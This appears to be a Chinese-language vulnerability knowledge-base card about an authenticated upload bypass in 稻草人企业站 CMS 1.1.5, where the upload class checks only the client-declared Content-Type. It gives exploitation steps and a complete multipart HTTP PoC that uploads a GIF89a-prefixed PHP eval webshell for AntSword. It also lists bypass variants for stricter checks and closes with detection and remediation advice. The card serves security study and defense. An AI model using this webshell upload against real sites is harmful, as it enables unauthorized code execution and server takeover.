---
id: web-generic-file-upload-dcr-cms-admin-upload-content-type-trust
title: 稻草人企业站 1.1.5 后台图片上传只校验 $_FILES type：改 Content-Type 为 image/jpeg 保留 .php 扩展名上传 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: dcr-cms-admin-upload-content-type-trust
tags:
- php
- file-upload
- webshell
- cms
- dcr
- mime-bypass
- content-type
- backend
cve: []
severity: high
confidence: high
affected_versions: 稻草人企业站 1.1.5（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T03:43:07+08:00'
  notes: 已对照原文与图08/09/10/12/14/07核对：class.upload.php 构造函数 allow_files 图片MIME数组、in_array 仅校验客户端声明的 Content-Type、Content-Type为 application/octet-stream 被拒、改 image/jpeg 且 filename=1.php 上传 GIF89a 加 script php 标签成功、落盘 uploads/huandeng/2020_05_25/2005250305168661.php 蚁剑连接均一致。修正：原文落盘名为服务端按日期时间生成并保留 .php 扩展名，卡内“原始文件名”表述已改为“原始扩展名保留（文件名可重命名）”。无sources/source_url/文章ID；与 beescms 卡/通用 content-type-trust 卡为同模式不同产品，保留。未验证点：PoC 端点与 Button1 值为截图复原，未复跑。
url: /docs/web/generic/file-upload/web-generic-file-upload-dcr-cms-admin-upload-content-type-trust/
draft: false
kb_aliases:
- 稻草人企业站后台任意文件上传
- class.upload.php allow_files 绕过
- Content-Type 白名单上传 php
- 蚁剑连接上传马
---

## 一句话结论

稻草人企业站 1.1.5 后台上传类 `include/class/class.upload.php` 只把 `$_FILES[$input_name]['type']`（即 multipart 请求里客户端声明的 Content-Type）与 `$allow_files` 图片 MIME 白名单做 `in_array` 比较，不校验扩展名和文件内容；上传时把文件名保留为 `1.php`、Content-Type 改为 `image/jpeg`，即可让 PHP 文件落到 `uploads/<模块>/<日期>/` 并被解析，响应还直接回显上传路径，蚁剑可连接。

## 原理

- **校验逻辑**：`cls_upload` 构造函数初始化 `$this->allow_files = array('image/jpg','image/jpeg','image/png','image/pjpeg', ...)`，上传时执行 `if(!in_array($file["type"], $this->allow_files)) { show_msg('你上传的文件文件类型['.$file["type"].']不在允许上传的类型之内',2); return ...; }`。
- **信任客户端**：PHP 的 `$_FILES[...]['type']` 来自 multipart 每个 part 的 `Content-Type` 头，完全由客户端控制，与文件真实内容无关。后端只判断这个字符串是否在白名单里，既没有用 `finfo_file()`/`getimagesize()` 读真实类型，也没有限制扩展名。
- **保留原始扩展名**：保存路径由模块/日期目录加服务端按日期时间生成的文件名组成（扩展名沿用上传文件名，如 `1.php` 被存为 `2005250305168661.php`），落到 `uploads/huandeng/2020_05_25/2005250305168661.php` 这类 Web 可访问目录，PHP 直接解析。
- **回显路径**：上传成功后面包屑/页面直接输出上传地址（原文图 07/11 可见），攻击者无需猜路径即可访问/连接。
- **面覆盖**：原文指出后台所有图片上传点复用这套 `class.upload.php` 校验，任意一处都可 getshell（幻灯、图片、产品图等）。

## 触发条件

- 已获得后台管理员权限（弱口令/默认口令/其他入口），能访问后台上传功能。
- 上传处理使用 `in_array($_FILES[...]['type'], $allow_files)` 形式的 MIME 白名单，未额外校验扩展名/文件头。
- 上传目录位于 Web 根内且允许脚本解析，原始扩展名被保留（文件名可由服务端重命名）。

## 利用步骤

1. 后台上传一张正常图片，确认功能可用，并观察返回的上传路径格式。
2. 构造 multipart 请求：字段名按上传点（原文为 `logo`），`filename="1.php"`，part 的 `Content-Type: image/jpeg`，内容以 `GIF89a` 开头后接 PHP 代码（如 `<script language="php">eval($_REQUEST[shell])</script>`）。
3. 提交请求；若服务端返回“文件类型不在允许范围内”，说明实际发送的 Content-Type 不是白名单值，调整该 part 的 Content-Type 后重放（原文对照：Content-Type 为 `application/octet-stream` 时被拒绝）。
4. 从响应中取得上传后的完整路径（如 `/dcr/uploads/huandeng/2020_05_25/2005250305168661.php`），访问确认解析，或用蚁剑连接 `?shell=...`。
5. 对其他后台图片上传点重复同样操作（同一上传类，均受影响）。

## PoC

```http
POST /dcr/dcr/huandeng_action.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="url"

http://www.dcrcms.com
------x
Content-Disposition: form-data; name="logo"; filename="1.php"
Content-Type: image/jpeg

GIF89a
<script language="php">eval($_REQUEST[shell])</script>
------x
Content-Disposition: form-data; name="Button1"

submit
------x--
```

说明：原文请求的具体后台端点未在截图中完整展示，以上按截图字段（`url`/`logo`/`Button1`）与 uploads 落点复原；`<script language="php">` 为旧版 PHP 支持的脚本标签，原文环境 PHP 5.4.45。未复跑。

## 变体与关联

- 通用技术：仅信任 multipart Content-Type 的上传绕过见 [[web-generic-file-upload-content-type-trust-bypass]]；本卡为稻草人企业站 `class.upload.php` 的产品实例。
- 同类产品实例：[[web-generic-file-upload-beescms-admin-upload-content-type-trust]]（BEEScms 同一模式）。
- 变体：Content-Type 可换成白名单内任意图片 MIME；若后端追加了 `getimagesize()`，需同时伪造图片头（GIF89a 已具备）；若限制扩展名，可尝试替代后缀/解析漏洞。
- 边界：后端改用 `finfo_file()` 读真实类型、强制重命名或上传目录禁解析时，本手法失效。

## 检测与防御

- **请求侧**：multipart part 的 Content-Type 与 filename 扩展名、文件内容不一致（如 `filename="1.php"` + `Content-Type: image/jpeg`）；上传内容含 `GIF89a` 后接 PHP 标签/函数；同一账号短时间上传多个脚本后缀文件。
- **落盘侧**：监控 `uploads/` 目录新增 `.php`/`.phtml` 等脚本文件；对上传目录做文件类型巡检与告警。
- **修复**：用 `finfo_file()`/`getimagesize()` 校验真实类型；扩展名白名单 + 服务端重命名；上传目录置于 Web 根外或禁止脚本解析；后台强口令与最小权限。
